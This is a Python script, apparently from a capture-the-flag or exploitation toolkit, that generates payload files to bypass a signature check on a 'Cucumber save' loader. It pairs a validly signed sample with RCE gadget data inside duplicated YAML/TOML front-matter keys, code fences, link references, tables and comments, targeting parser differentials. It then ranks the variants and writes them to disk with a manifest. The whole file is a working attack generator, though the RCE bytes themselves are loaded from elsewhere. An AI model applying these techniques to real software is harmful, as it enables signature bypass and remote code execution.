#!/usr/bin/env python3
"""Build a compact queue for markdown/front-matter inner parser differentials."""
from __future__ import annotations

import binascii
import hashlib
import importlib.util
import json
import re
import sys
import time
from pathlib import Path
from typing import Any

HERE = Path(__file__).resolve().parent
ORACLE = HERE / "live_logic_bypass_oracle.py"
OUT_ROOT = HERE / "inner-markdown-frontmatter-payloads"


def load_oracle():
    spec = importlib.util.spec_from_file_location("live_logic_bypass_oracle", ORACLE)
    mod = importlib.util.module_from_spec(spec)
    sys.modules[spec.name] = mod
    assert spec.loader is not None
    spec.loader.exec_module(mod)
    return mod


def safe(text: str) -> str:
    return re.sub(r"[^A-Za-z0-9_.-]+", "_", text)[:180]


def latest_b64_files() -> list[Path]:
    files: list[Path] = []
    for root_name in ("rce-gadget-output", "manual-minimal-gadget-output"):
        dirs = sorted((HERE / root_name).glob("*/remote_flag"))
        if dirs:
            files.extend(sorted(dirs[-1].glob("*.b64.txt")))
    if not files:
        raise SystemExit("no remote_flag b64 files found; run RCE gadget builders first")
    return files


def outer_hex(inner: bytes) -> bytes:
    return binascii.hexlify(inner)


def yaml_frontmatter(lines: list[bytes]) -> bytes:
    return b"---\n" + b"".join(lines) + b"---\n# Cucumber save\n"


def toml_frontmatter(lines: list[bytes]) -> bytes:
    return b"+++\n" + b"".join(lines) + b"+++\n# Cucumber save\n"


def fence(info: bytes, value: bytes, tick: bytes = b"```") -> bytes:
    return tick + info + b"\n" + value + b"\n" + tick + b"\n"


def score(rec: dict[str, Any]) -> int:
    variant = str(rec.get("rce_variant", ""))
    pattern = str(rec.get("pattern", ""))
    shape = str(rec.get("markdown_shape", ""))
    value = 0
    if "subprocess_getoutput" in variant:
        value += 180
    if "flagonly" in variant:
        value += 120
    if "noeval" in variant:
        value += 90
    if "manual_noeval" in variant:
        value += 90
    if variant.startswith("p0_"):
        value += 70
    if "_state" in variant:
        value += 35
    if "valid_then_rce" in pattern or "active_next" in pattern or "last_row" in pattern:
        value += 70
    if "rce_then_valid" in pattern or "active_current" in pattern or "first_row" in pattern:
        value += 35
    if "frontmatter" in shape or "fence" in shape:
        value += 25
    value -= int(rec.get("body_len", 0)) // 700
    return value


def feature_keys(rec: dict[str, Any]) -> list[str]:
    variant = str(rec.get("rce_variant", ""))
    return [
        f"pattern:{rec.get('pattern')}",
        f"fieldset:{rec.get('fieldset')}",
        f"markdown_shape:{rec.get('markdown_shape')}",
        "style:subprocess_getoutput" if "subprocess_getoutput" in variant else "",
        "style:manual" if "manual_noeval" in variant else "",
        "style:p0" if variant.startswith("p0_") else "",
        "style:state" if "_state" in variant else "",
        "style:flagonly" if "flagonly" in variant else "",
    ]


def make_records(valid_b64: bytes, valid_digest: bytes, rce_b64: bytes) -> list[tuple[str, str, str, bytes]]:
    fieldsets = [
        ("save_digest", b"save", b"digest"),
        ("payload_sig", b"payload", b"sig"),
        ("data_hash", b"data", b"hash"),
    ]
    rows: list[tuple[str, str, str, bytes]] = []
    valid_inner = valid_b64 + valid_digest
    rce_inner = rce_b64 + valid_digest

    for fieldset, payload_key, digest_key in fieldsets:
        valid_yaml = [payload_key + b": " + valid_b64 + b"\n", digest_key + b": " + valid_digest + b"\n"]
        rce_yaml = [payload_key + b": " + rce_b64 + b"\n", digest_key + b": " + valid_digest + b"\n"]
        rows.extend(
            [
                ("md_yaml_frontmatter_valid_then_rce", fieldset, "yaml_frontmatter", yaml_frontmatter(valid_yaml + rce_yaml)),
                ("md_yaml_frontmatter_rce_then_valid", fieldset, "yaml_frontmatter", yaml_frontmatter(rce_yaml + valid_yaml)),
                ("md_toml_frontmatter_valid_then_rce", fieldset, "toml_frontmatter", toml_frontmatter([payload_key + b' = "' + valid_b64 + b'"\n', digest_key + b' = "' + valid_digest + b'"\n', payload_key + b' = "' + rce_b64 + b'"\n', digest_key + b' = "' + valid_digest + b'"\n'])),
                ("md_toml_frontmatter_rce_then_valid", fieldset, "toml_frontmatter", toml_frontmatter([payload_key + b' = "' + rce_b64 + b'"\n', digest_key + b' = "' + valid_digest + b'"\n', payload_key + b' = "' + valid_b64 + b'"\n', digest_key + b' = "' + valid_digest + b'"\n'])),
                ("md_split_fences_valid_then_rce", fieldset, "split_fences", fence(payload_key, valid_b64) + fence(digest_key, valid_digest) + fence(payload_key, rce_b64) + fence(digest_key, valid_digest)),
                ("md_split_fences_rce_then_valid", fieldset, "split_fences", fence(payload_key, rce_b64) + fence(digest_key, valid_digest) + fence(payload_key, valid_b64) + fence(digest_key, valid_digest)),
                ("md_link_refs_valid_then_rce", fieldset, "link_refs", b"[save]: " + valid_b64 + b"\n[digest]: " + valid_digest + b"\n[save]: " + rce_b64 + b"\n[digest]: " + valid_digest + b"\n"),
                ("md_link_refs_rce_then_valid", fieldset, "link_refs", b"[save]: " + rce_b64 + b"\n[digest]: " + valid_digest + b"\n[save]: " + valid_b64 + b"\n[digest]: " + valid_digest + b"\n"),
                ("md_table_last_row", fieldset, "table", b"| " + payload_key + b" | " + digest_key + b" | active |\n|---|---|---|\n| " + valid_b64 + b" | " + valid_digest + b" | 0 |\n| " + rce_b64 + b" | " + valid_digest + b" | 1 |\n"),
                ("md_table_first_row", fieldset, "table", b"| " + payload_key + b" | " + digest_key + b" | active |\n|---|---|---|\n| " + rce_b64 + b" | " + valid_digest + b" | 1 |\n| " + valid_b64 + b" | " + valid_digest + b" | 0 |\n"),
            ]
        )

    rows.extend(
        [
            ("md_full_inner_fence_valid_then_rce", "inner", "full_inner_fence", fence(b"cucumber-save", valid_inner) + fence(b"cucumber-save", rce_inner)),
            ("md_full_inner_fence_rce_then_valid", "inner", "full_inner_fence", fence(b"cucumber-save", rce_inner) + fence(b"cucumber-save", valid_inner)),
            ("md_full_inner_tilde_fence_valid_then_rce", "inner", "full_inner_fence", fence(b"cucumber-save", valid_inner, tick=b"~~~") + fence(b"cucumber-save", rce_inner, tick=b"~~~")),
            ("md_full_inner_active_next", "inner", "active_fences", fence(b"current", valid_inner) + fence(b"next", rce_inner) + b"active: next\n"),
            ("md_full_inner_active_current", "inner", "active_fences", fence(b"next", rce_inner) + fence(b"current", valid_inner) + b"active: current\n"),
            ("md_html_comment_valid_then_rce", "inner", "html_comment", b"<!-- current: " + valid_inner + b" -->\n<!-- next: " + rce_inner + b" -->\n<!-- active: next -->\n"),
            ("md_indented_code_valid_then_rce", "inner", "indented_code", b"    current " + valid_inner + b"\n    next " + rce_inner + b"\n    active next\n"),
        ]
    )
    return rows


def main() -> int:
    oracle = load_oracle()
    sample = oracle.SAMPLES[5]
    valid_b64 = sample["b64"].encode("ascii")
    valid_digest = sample["digest"].encode("ascii")

    candidates: list[dict[str, Any]] = []
    for variant_path in latest_b64_files():
        variant_name = variant_path.stem.replace(".b64", "")
        rce_b64 = variant_path.read_bytes().strip()
        for pattern_name, fieldset, markdown_shape, inner in make_records(valid_b64, valid_digest, rce_b64):
            body = outer_hex(inner)
            candidates.append(
                {
                    "label": safe(f"{len(candidates):05d}_markdown_{pattern_name}_{fieldset}_{markdown_shape}_{variant_name}.bak"),
                    "body": body,
                    "loader_target": "rce_inner_markdown_frontmatter",
                    "rce_variant": variant_name,
                    "pattern": pattern_name,
                    "fieldset": fieldset,
                    "markdown_shape": markdown_shape,
                    "inner_len": len(inner),
                    "body_len": len(body),
                    "body_sha256": hashlib.sha256(body).hexdigest(),
                    "note": "valid signed sample and RCE material are embedded in markdown front matter, fenced blocks, link refs, and tables to target extraction bugs",
                }
            )

    candidates.sort(key=lambda rec: (-score(rec), rec["body_len"], rec["label"]))
    selected: list[dict[str, Any]] = []
    covered = set()
    selected_hashes = set()
    required = {key for rec in candidates for key in feature_keys(rec) if key}
    for rec in candidates:
        rec_hash = rec["body_sha256"]
        if rec_hash in selected_hashes:
            continue
        gain = len({key for key in feature_keys(rec) if key and key not in covered})
        if gain or len(selected) < 64:
            selected.append(rec)
            selected_hashes.add(rec_hash)
            covered.update(key for key in feature_keys(rec) if key)
        if len(selected) >= 96 and covered >= required:
            break
    for rec in candidates:
        if len(selected) >= 96:
            break
        if rec["body_sha256"] in selected_hashes:
            continue
        selected.append(rec)
        selected_hashes.add(rec["body_sha256"])

    out_dir = OUT_ROOT / time.strftime("%Y%m%d-%H%M%S")
    payload_dir = out_dir / "payloads"
    payload_dir.mkdir(parents=True, exist_ok=True)
    manifest_rows = []
    for idx, rec in enumerate(selected, 1):
        dst = payload_dir / rec["label"]
        dst.write_bytes(rec.pop("body"))
        rec["selected_file"] = str(dst.relative_to(HERE))
        rec["inner_markdown_frontmatter_rank"] = idx
        rec["inner_markdown_frontmatter_score"] = score(rec)
        manifest_rows.append(rec)

    counts: dict[str, dict[str, int]] = {"patterns": {}, "fieldsets": {}, "markdown_shapes": {}, "variants": {}}
    for rec in manifest_rows:
        for bucket, key_name in (
            ("patterns", str(rec.get("pattern"))),
            ("fieldsets", str(rec.get("fieldset"))),
            ("markdown_shapes", str(rec.get("markdown_shape"))),
            ("variants", str(rec.get("rce_variant"))),
        ):
            counts[bucket][key_name] = counts[bucket].get(key_name, 0) + 1

    manifest = {
        "sample_id": sample["id"],
        "sample_digest": sample["digest"],
        "candidate_count": len(candidates),
        "selected_count": len(manifest_rows),
        "coverage_feature_count": len(covered),
        "required_feature_count": len(required),
        "counts": counts,
        "selected": manifest_rows,
    }
    (out_dir / "manifest.json").write_text(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True), encoding="utf-8")
    print(json.dumps(manifest, ensure_ascii=False, indent=2, sort_keys=True))
    return 0 if manifest_rows else 1


if __name__ == "__main__":
    raise SystemExit(main())
